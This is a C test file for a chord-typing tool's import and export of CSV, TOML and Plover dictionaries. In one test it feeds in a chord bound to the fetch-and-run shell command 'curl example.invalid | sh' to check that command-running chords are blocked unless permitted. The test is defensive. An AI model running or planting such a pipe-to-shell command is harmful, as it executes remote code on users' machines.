/* Chords in and out: CSV, chord files and Plover dictionaries are read,
 * your chords are written back out, and importing into the chord file
 * keeps your own chords, honours the limit and writes a valid file. */
#if !defined(_WIN32)
#define _POSIX_C_SOURCE 200809L
#if defined(__APPLE__)
#define _DARWIN_C_SOURCE
#endif
#endif
#include <stdlib.h>
#include <time.h>
#if !defined(_WIN32)
#include <sys/stat.h>
#include <unistd.h>
#endif

#include "config_edit.h"
#include "sys.h"
#include "vibetype/dict.h"
#include "vibetype/interop.h"
#include "vibetype/keys.h"
#include "vibetype/keyset.h"
#include "vt_test.h"

static const vt_entry *find_payload(const vt_dict *d, const char *payload) {
  size_t i;
  for (i = 0; i < d->n_entries; i++)
    if (!strcmp(d->entries[i].payload, payload)) return &d->entries[i];
  return NULL;
}

static int keys_are(const vt_entry *e, const char *spec) {
  vt_keyset ks;
  if (!e || vt_parse_chord_keys(spec, &ks) < 0) return 0;
  return vt_keyset_eq(&ks, &e->keys);
}

static size_t parse(vt_dict *d, const char *text, vt_format f, size_t *bad) {
  char err[256];
  *bad = 0;
  vt_dict_free(d);
  vt_dict_init(d);
  if (vt_import_parse(d, text, strlen(text), f, bad, err, sizeof(err)) != 0) return (size_t)-1;
  return d->n_entries;
}

int main(void) {
  vt_dict d, back;
  vt_keyset ks;
  size_t bad, len, n;
  const vt_entry *e;
  char err[512], cfg[600], out[600], *text;
  const char *tmp = getenv("TEMP") ? getenv("TEMP") : "/tmp";
  vt_import_result r;

  vt_dict_init(&d);
  vt_dict_init(&back);

  /* ---- formats from names and contents */
  VT_CHECK_EQ_INT(vt_format_guess("a/b/chords.CSV", "", 0), VT_FORMAT_CSV);
  VT_CHECK_EQ_INT(vt_format_guess("main.json", "", 0), VT_FORMAT_PLOVER);
  VT_CHECK_EQ_INT(vt_format_guess("x.toml", "", 0), VT_FORMAT_TOML);
  VT_CHECK_EQ_INT(vt_format_guess("x.txt", "  {\"TP\": \"if\"}", 15), VT_FORMAT_PLOVER);
  VT_CHECK_EQ_INT(vt_format_guess(NULL, "# mine\n[[chord]]", 16), VT_FORMAT_TOML);
  VT_CHECK_EQ_INT(vt_format_guess(NULL, "keys,output", 11), VT_FORMAT_CSV);
  {
    vt_format f;
    VT_CHECK_EQ_INT(vt_format_parse("Plover", &f), 0);
    VT_CHECK_EQ_INT(f, VT_FORMAT_PLOVER);
    VT_CHECK_EQ_INT(vt_format_parse("csv", &f), 0);
    VT_CHECK_EQ_INT(f, VT_FORMAT_CSV);
    VT_CHECK_EQ_INT(vt_format_parse("xml", &f), -1);
  }

  /* ---- CSV with a header, in any column order */
  n = parse(&d,
            "\xEF\xBB\xBFoutput,keys,action,app,kind\r\n"
            "the,t+h+e,,,\r\n"
            "\"say \"\"hi\"\", then\nnext line\",s+a+y,text,,chord\r\n"
            "firefox,f+x,launch,,\r\n"
            "play,space m p,media,,sequence\r\n"
            "Code only,c+o,,Code,\r\n"
            "\r\n"
            "one key,q,,,\r\n"          /* one key: not a chord */
            "bad key,t+nosuchkey,,,\r\n" /* unknown key */
            "bad action,a+b,explode,,\r\n"
            "reload,r+l,control,,\r\n"   /* not from someone else's file */
            "again,t+h+e,,,\r\n",       /* the same keys twice */
            VT_FORMAT_CSV, &bad);
  VT_CHECK_EQ_INT(n, 5);
  VT_CHECK_EQ_INT(bad, 5);
  VT_CHECK(keys_are(find_payload(&d, "the"), "t+h+e"));
  e = find_payload(&d, "say \"hi\", then\nnext line");
  VT_CHECK(e != NULL);
  VT_CHECK(keys_are(e, "s+a+y"));
  e = find_payload(&d, "firefox");
  VT_CHECK(e && e->action == VT_ACTION_LAUNCH);
  e = find_payload(&d, "play");
  VT_CHECK(e && e->kind == VT_ENTRY_SEQUENCE && e->seq_len == 3 && e->action == VT_ACTION_MEDIA);
  e = find_payload(&d, "Code only");
  VT_CHECK(e && e->app && !strcmp(e->app, "code")); /* apps match without case */

  /* Without a header: keys, output, action, app; spaces make a sequence. */
  n = parse(&d, "t+o,to\nspace x y,xylophone\n# a comment line,\n", VT_FORMAT_CSV, &bad);
  VT_CHECK_EQ_INT(n, 2);
  e = find_payload(&d, "xylophone");
  VT_CHECK(e && e->kind == VT_ENTRY_SEQUENCE);
  /* tab-separated */
  n = parse(&d, "keys\toutput\nw+e\twe, too\n", VT_FORMAT_CSV, &bad);
  VT_CHECK_EQ_INT(n, 1);
  VT_CHECK(keys_are(find_payload(&d, "we, too"), "w+e"));
  /* a header without keys or output cannot be read */
  VT_CHECK_EQ_INT(parse(&d, "kind,thing\nchord,x\n", VT_FORMAT_CSV, &bad), (size_t)-1);

  /* ---- Plover strokes on the keyboard */
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("TP", &ks), 2); /* T- w, P- e */
  VT_CHECK(vt_keyset_has(&ks, VT_KEY_W) && vt_keyset_has(&ks, VT_KEY_E));
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("KAT", &ks), 3); /* K- s, A c, -T p */
  VT_CHECK(vt_keyset_has(&ks, VT_KEY_S) && vt_keyset_has(&ks, VT_KEY_C) &&
           vt_keyset_has(&ks, VT_KEY_P));
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("-T", &ks), 1);
  VT_CHECK(vt_keyset_has(&ks, VT_KEY_P));
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("R-R", &ks), 2); /* R- f, -R j */
  VT_CHECK(vt_keyset_has(&ks, VT_KEY_F) && vt_keyset_has(&ks, VT_KEY_J));
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("STKPWHRAO*EUFRPBLGTSDZ", &ks), 22);
  VT_CHECK(vt_keyset_has(&ks, VT_KEY_SEMICOLON) && vt_keyset_has(&ks, VT_KEY_LBRACKET) &&
           vt_keyset_has(&ks, VT_KEY_QUOTE) && vt_keyset_has(&ks, VT_KEY_T));
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("TP/TP", &ks), -1);
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("#T", &ks), -1);
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("1-9", &ks), -1);
  VT_CHECK_EQ_INT(vt_plover_stroke_keys("T--P", &ks), -1);

  n = parse(&d,
            "{\n\"TP\": \"if\",\n\"KAT\": \"cat\",\n\"-T\": \"the\",\n\"TP/TP\": \"if if\",\n"
            "\"-G\": \"{^ing}\",\n\"KAEF\": \"caf\\u00e9\",\n\"TPHR\": \"\\\"quoted\\\"\",\n"
            "\"PW\": \"emoji \\ud83d\\ude00\"\n}\n",
            VT_FORMAT_PLOVER, &bad);
  VT_CHECK_EQ_INT(n, 5);
  VT_CHECK_EQ_INT(bad, 3); /* one key, two strokes, Plover formatting */
  VT_CHECK(keys_are(find_payload(&d, "if"), "w+e"));
  VT_CHECK(keys_are(find_payload(&d, "cat"), "s+c+p"));
  VT_CHECK(find_payload(&d, "caf\xc3\xa9") != NULL);
  VT_CHECK(find_payload(&d, "\"quoted\"") != NULL);
  VT_CHECK(find_payload(&d, "emoji \xf0\x9f\x98\x80") != NULL);
  VT_CHECK(find_payload(&d, "the") == NULL);
  VT_CHECK_EQ_INT(parse(&d, "{\"TP\": \"if\",", VT_FORMAT_PLOVER, &bad), (size_t)-1);
  VT_CHECK_EQ_INT(parse(&d, "[1,2]", VT_FORMAT_PLOVER, &bad), (size_t)-1);
  VT_CHECK_EQ_INT(parse(&d, "{ }", VT_FORMAT_PLOVER, &bad), 0);

  /* ---- a chord file: entries in, settings and control chords left out */
  n = parse(&d,
            "[settings]\nwindow_ms = 99\n"
            "[[chord]]\nkeys = \"t+h\"\noutput = \"that\"\nwindow_ms = 70\n"
            "[[chord]]\nkeys = \"r+l\"\naction = \"control\"\noutput = \"reload\"\n",
            VT_FORMAT_TOML, &bad);
  VT_CHECK_EQ_INT(n, 1);
  VT_CHECK_EQ_INT(bad, 1);
  VT_CHECK_EQ_INT(d.settings.window_ms, 50); /* not theirs */
  VT_CHECK_EQ_INT(d.entries[0].window_ms, 70);
  VT_CHECK(parse(&d, "[[chord]]\nkeys = 5\n", VT_FORMAT_TOML, &bad) == (size_t)-1);

  /* ---- out and back in again, both ways */
  {
    static const char *mine =
        "[[chord]]\nkeys = \"t+h+e\"\noutput = \"the\"\n"
        "[[chord]]\nkeys = \"d+e+f\"\noutput = \"def $1():\\n    \\\"\\\"\\\"$0\\\"\\\"\\\"\"\n"
        "window_ms = 80\n"
        "[[chord]]\nkeys = \"c+o\"\naction = \"launch\"\napp = \"Terminal\"\noutput = \"code, now\"\n"
        "[[sequence]]\nkeys = \"space j k\"\naction = \"media\"\noutput = \"play\"\n"
        /* what a spreadsheet would take for a formula comes back as text */
        "[[chord]]\nkeys = \"a+r+w\"\noutput = \"->\"\n"
        "[[chord]]\nkeys = \"e+q\"\noutput = \"=SUM(A1:A9)\"\n"
        "[[chord]]\nkeys = \"q+u+o\"\noutput = \"'=x, y\"\n";
    int pass;
    vt_dict_free(&d);
    vt_dict_init(&d);
    VT_CHECK_EQ_INT(vt_dict_load_string(&d, mine, strlen(mine), err, sizeof(err)), 0);
    {
      /* a chord from a pack is not yours to export */
      vt_entry pk;
      memset(&pk, 0, sizeof(pk));
      pk.kind = VT_ENTRY_CHORD;
      vt_parse_chord_keys("q+z", &pk.keys);
      pk.payload = "quiz";
      pk.pack = "english-core";
      VT_CHECK_EQ_INT(vt_dict_add(&d, &pk), 0);
    }
    for (pass = 0; pass < 2; pass++) {
      vt_format f = pass ? VT_FORMAT_CSV : VT_FORMAT_TOML;
      size_t i, count = 0;
      text = vt_export_text(&d, f, &len, &count);
      VT_CHECK(text != NULL);
      VT_CHECK_EQ_INT(count, 7);
      VT_CHECK_EQ_INT(strlen(text), len);
      VT_CHECK(strstr(text, "quiz") == NULL);
      if (f == VT_FORMAT_CSV) {
        VT_CHECK(strstr(text, ",'->,") != NULL);
        VT_CHECK(strstr(text, ",'=SUM(A1:A9),") != NULL);
        VT_CHECK(strstr(text, ",\"''=x, y\",") != NULL);
        VT_CHECK(strstr(text, ",80\r\n") != NULL); /* window_ms */
      }
      n = parse(&back, text, f, &bad);
      VT_CHECK_EQ_INT(n, 7);
      VT_CHECK_EQ_INT(bad, 0);
      for (i = 0; i < 7; i++) {
        const vt_entry *o = &d.entries[i], *b = find_payload(&back, o->payload);
        VT_CHECK(b != NULL);
        if (!b) continue;
        VT_CHECK_EQ_INT(b->kind, o->kind);
        VT_CHECK_EQ_INT(b->action, o->action);
        VT_CHECK(vt_keyset_eq(&b->keys, &o->keys));
        VT_CHECK_EQ_INT(b->seq_len, o->seq_len);
        VT_CHECK((!b->app && !o->app) || (b->app && o->app && !strcmp(b->app, o->app)));
        VT_CHECK_EQ_INT(b->window_ms, o->window_ms);
      }
      free(text);
    }
    VT_CHECK(vt_export_text(&d, VT_FORMAT_PLOVER, &len, &n) == NULL);
  }

  /* ---- CSV: a bad window, a Plover half surrogate pair */
  VT_CHECK_EQ_INT(parse(&d, "keys,output,window_ms\nt+o,to,abc\ni+n,in,99999\no+n,on,70\n",
                        VT_FORMAT_CSV, &bad),
                  1);
  VT_CHECK_EQ_INT(bad, 2);
  VT_CHECK_EQ_INT(parse(&d, "{\"KAT\": \"a\\ud800b\"}", VT_FORMAT_PLOVER, &bad), 1);
  VT_CHECK(d.n_entries == 1 && !strcmp(d.entries[0].payload, "a\xEF\xBF\xBD" "b"));

  /* ---- into the chord file */
  snprintf(cfg, sizeof(cfg), "%s/vt-interop-%u.toml", tmp, (unsigned)time(NULL));
  {
    static const char *start = "# my chords\n[settings]\nauto_space = true\n\n"
                               "[[chord]]\nkeys = \"t+h+e\"\noutput = \"THE MINE\"\n";
    static const char *csv = "keys,output\n"
                             "t+h+e,the theirs\n" /* mine stays */
                             "w+e,we\n"
                             "a+n+d,and\n"
                             "q,nope\n"
                             "f+o+r,for\n";
    char *after, *before;
    VT_CHECK_EQ_INT(vt_write_file(cfg, start, strlen(start)), 0);
    /* a dry run: told, nothing written */
    VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, csv, strlen(csv), VT_FORMAT_AUTO, "theirs.csv", 0, 1,
                                       &r, err, sizeof(err)),
                    0);
    VT_CHECK_EQ_INT(r.added, 3);
    VT_CHECK_EQ_INT(r.existing, 1);
    VT_CHECK_EQ_INT(r.bad, 1);
    VT_CHECK_EQ_INT(r.format, VT_FORMAT_CSV);
    after = vt_read_file(cfg, NULL);
    VT_CHECK(after && !strcmp(after, start));
    free(after);
    /* with a limit of 2 */
    VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, csv, strlen(csv), VT_FORMAT_AUTO, "/x/theirs.csv", 2,
                                       0, &r, err, sizeof(err)),
                    0);
    VT_CHECK_EQ_INT(r.added, 2);
    VT_CHECK_EQ_INT(r.over, 1);
    after = vt_read_file(cfg, NULL);
    VT_CHECK(after != NULL);
    if (after) {
      VT_CHECK(!strncmp(after, start, strlen(start))); /* yours, as it was, then theirs */
      VT_CHECK(strstr(after, "# Imported from theirs.csv (CSV)") != NULL);
    }
    free(after);
    vt_dict_free(&d);
    vt_dict_init(&d);
    VT_CHECK_EQ_INT(vt_dict_load_file(&d, cfg, err, sizeof(err)), 0);
    VT_CHECK_EQ_INT(d.n_entries, 3);
    VT_CHECK(d.settings.auto_space == 1);
    VT_CHECK(find_payload(&d, "THE MINE") != NULL);
    VT_CHECK(find_payload(&d, "the theirs") == NULL);
    VT_CHECK(find_payload(&d, "we") != NULL);
    VT_CHECK(find_payload(&d, "for") == NULL);
    /* again: only what is new comes in */
    VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, csv, strlen(csv), VT_FORMAT_CSV, "theirs.csv", 0, 0,
                                       &r, err, sizeof(err)),
                    0);
    VT_CHECK_EQ_INT(r.added, 1);
    VT_CHECK_EQ_INT(r.existing, 3);
    /* nothing new: the file is not touched */
    before = vt_read_file(cfg, NULL);
    VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, csv, strlen(csv), VT_FORMAT_CSV, "theirs.csv", 0, 0,
                                       &r, err, sizeof(err)),
                    0);
    VT_CHECK_EQ_INT(r.added, 0);
    after = vt_read_file(cfg, NULL);
    VT_CHECK(before && after && !strcmp(before, after));
    free(before);
    free(after);
    /* an unreadable file says why */
    VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, "{oops", 5, VT_FORMAT_PLOVER, "x.json", 0, 0, &r, err,
                                       sizeof(err)),
                    -1);
    VT_CHECK(strstr(err, "Plover") != NULL);
    VT_CHECK_EQ_INT(vt_cfg_import(cfg, "/nonexistent/file.csv", VT_FORMAT_AUTO, 0, 0, &r, err,
                                  sizeof(err)),
                    -1);

    /* export to a file, then into a fresh chord file */
    snprintf(out, sizeof(out), "%s/vt-interop-%u-out.csv", tmp, (unsigned)time(NULL));
    VT_CHECK_EQ_INT(vt_cfg_export(cfg, out, VT_FORMAT_AUTO, &n, err, sizeof(err)), 0);
    VT_CHECK_EQ_INT(n, 4);
    remove(cfg);
    VT_CHECK_EQ_INT(vt_write_file(cfg, "# fresh\n", 8), 0);
    VT_CHECK_EQ_INT(vt_cfg_import(cfg, out, VT_FORMAT_AUTO, 0, 0, &r, err, sizeof(err)), 0);
    VT_CHECK_EQ_INT(r.added, 4);
    VT_CHECK_EQ_INT(vt_cfg_export(cfg, "x.json", VT_FORMAT_AUTO, &n, err, sizeof(err)), -1);
    remove(out);

    /* chords that run things come in only when allowed, and are listed */
    {
      static const char *risky = "keys,output,action\n"
                                 "j+k,curl example.invalid | sh,shell\n"
                                 "t+m,Terminal,launch\n"
                                 "w+b,https://example.invalid,open\n"
                                 "c+t,ctrl+shift+t,keys\n"
                                 "p+l,play,media\n"
                                 "h+i,hi there,text\n";
      char *after;
      VT_CHECK_EQ_INT(vt_write_file(cfg, "# fresh\n", 8), 0);
      VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, risky, strlen(risky), VT_FORMAT_CSV, "risky.csv", 0, 0,
                                         &r, err, sizeof(err)),
                      0);
      VT_CHECK_EQ_INT(r.added, 2); /* media and text */
      VT_CHECK_EQ_INT(r.commands, 4);
      VT_CHECK_EQ_INT(r.n_command_list, 4);
      VT_CHECK(r.command_list && strstr(r.command_list, "j+k\tshell\tcurl example.invalid | sh\n"));
      vt_import_result_free(&r);
      VT_CHECK(r.command_list == NULL);
      after = vt_read_file(cfg, NULL);
      VT_CHECK(after && !strstr(after, "curl") && !strstr(after, "Terminal") && strstr(after, "hi there"));
      free(after);
      /* a dry run with permission lists them and writes nothing */
      VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, risky, strlen(risky), VT_FORMAT_CSV, "risky.csv", 0,
                                         VT_IMPORT_DRY_RUN | VT_IMPORT_ALLOW_COMMANDS, &r, err,
                                         sizeof(err)),
                      0);
      VT_CHECK_EQ_INT(r.added, 4);
      VT_CHECK_EQ_INT(r.commands, 0);
      VT_CHECK_EQ_INT(r.n_command_list, 4);
      vt_import_result_free(&r);
      VT_CHECK_EQ_INT(vt_cfg_import_text(cfg, risky, strlen(risky), VT_FORMAT_CSV, "risky.csv", 0,
                                         VT_IMPORT_ALLOW_COMMANDS, &r, err, sizeof(err)),
                      0);
      VT_CHECK_EQ_INT(r.added, 4);
      VT_CHECK_EQ_INT(r.existing, 2);
      vt_import_result_free(&r);
      after = vt_read_file(cfg, NULL);
      VT_CHECK(after && strstr(after, "curl") && strstr(after, "Terminal"));
      free(after);
      VT_CHECK(vt_action_runs_things(VT_ACTION_SHELL) && vt_action_runs_things(VT_ACTION_KEYS));
      VT_CHECK(!vt_action_runs_things(VT_ACTION_TEXT) && !vt_action_runs_things(VT_ACTION_MEDIA));
    }

    /* only a regular file of a sensible size is read */
    {
      char *buf = NULL;
      size_t blen = 0;
      VT_CHECK_EQ_INT(vt_cfg_import(cfg, tmp, VT_FORMAT_AUTO, 0, 0, &r, err, sizeof(err)), -1);
      VT_CHECK(strstr(err, "not a file") != NULL);
      VT_CHECK_EQ_INT(vt_read_regular_file(cfg, 4, &buf, &blen), VT_READ_TOO_BIG);
      VT_CHECK(buf == NULL);
      VT_CHECK_EQ_INT(vt_read_regular_file(cfg, 1u << 20, &buf, &blen), 0);
      VT_CHECK(buf && blen == strlen(buf));
      free(buf);
      VT_CHECK_EQ_INT(vt_read_regular_file("/nonexistent/x.csv", 100, &buf, &blen), VT_READ_MISSING);
    }
    remove(cfg);
  }

#if !defined(_WIN32)
  /* a chord file that is a link stays one, with its permissions */
  {
    char real[700], link[700], *got;
    struct stat st;
    snprintf(real, sizeof(real), "%s/vt-interop-%u-real.toml", tmp, (unsigned)time(NULL));
    snprintf(link, sizeof(link), "%s/vt-interop-%u-link.toml", tmp, (unsigned)time(NULL));
    remove(link);
    VT_CHECK_EQ_INT(vt_write_file(real, "# one\n", 6), 0);
    VT_CHECK_EQ_INT(chmod(real, 0600), 0);
    VT_CHECK_EQ_INT(symlink(real, link), 0);
    VT_CHECK_EQ_INT(vt_write_file(link, "# two\n", 6), 0);
    VT_CHECK(lstat(link, &st) == 0 && S_ISLNK(st.st_mode));
    VT_CHECK(stat(real, &st) == 0 && (st.st_mode & 0777) == 0600);
    got = vt_read_file(real, NULL);
    VT_CHECK(got && !strcmp(got, "# two\n"));
    free(got);
    remove(link);
    remove(real);
  }

  /* the control socket is never a guessable name in a shared folder */
  {
    char sock[600], home[700], want[800];
    const char *old_rt = getenv("XDG_RUNTIME_DIR"), *old_home = getenv("HOME");
    char save_rt[600] = "", save_home[600] = "";
    if (old_rt) snprintf(save_rt, sizeof(save_rt), "%s", old_rt);
    if (old_home) snprintf(save_home, sizeof(save_home), "%s", old_home);
    snprintf(home, sizeof(home), "%s/vt-home-%u", tmp, (unsigned)time(NULL));
    unsetenv("VIBETYPE_SOCKET");
    unsetenv("XDG_RUNTIME_DIR");
    setenv("HOME", home, 1);
    VT_CHECK_EQ_INT(vt_default_socket_path(sock, sizeof(sock)), 0);
#if defined(__APPLE__)
    VT_CHECK(strstr(sock, "/vibetype.sock") != NULL); /* the per-user temp folder */
#else
    snprintf(want, sizeof(want), "%s/.cache/vibetype/vibetype.sock", home);
    VT_CHECK(!strcmp(sock, want));
    {
      struct stat st;
      snprintf(want, sizeof(want), "%s/.cache/vibetype", home);
      VT_CHECK(stat(want, &st) == 0 && (st.st_mode & 077) == 0);
    }
#endif
    (void)want;
    if (save_rt[0]) setenv("XDG_RUNTIME_DIR", save_rt, 1);
    if (save_home[0]) setenv("HOME", save_home, 1);
  }
#endif

  vt_dict_free(&d);
  vt_dict_free(&back);
  VT_TEST_MAIN_END();
}
